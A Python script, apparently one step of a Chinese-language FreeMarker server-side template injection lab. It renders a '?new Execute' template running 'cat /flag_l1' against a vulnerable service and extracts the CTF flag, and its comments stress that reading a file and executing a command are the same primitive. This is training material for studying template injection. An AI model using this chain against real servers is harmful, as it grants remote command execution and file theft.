"""L1b · 用 ?new Execute 读文件（19180）

和 L2 用的是同一条 ?new Execute 链，但目标是读 flag 文件——
强调「读文件」和「执行命令」在 FreeMarker SSTI 里是同一个原语：
Execute 只是把参数交给 Runtime.exec，cat 也是一条命令而已。

跑法：python3 01b_file_read.py
"""

import sys

from _util import VULN, exec_ftl, find_flag, render


def main():
    print("L1b · ?new Execute 读文件\n")
    tpl = exec_ftl('"cat /flag_l1"')
    r = render(VULN, tpl)
    print("  模板参数: %s" % tpl)
    print("  rendered: %s" % r["rendered"].strip())

    flag = find_flag(r["rendered"])
    if not flag:
        print("[-] 没拿到 flag。", file=sys.stderr)
        return 1

    print("\n[+] L1 flag: %s" % flag)
    print("    要点：这一步已经在执行命令了，只是命令是 cat。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
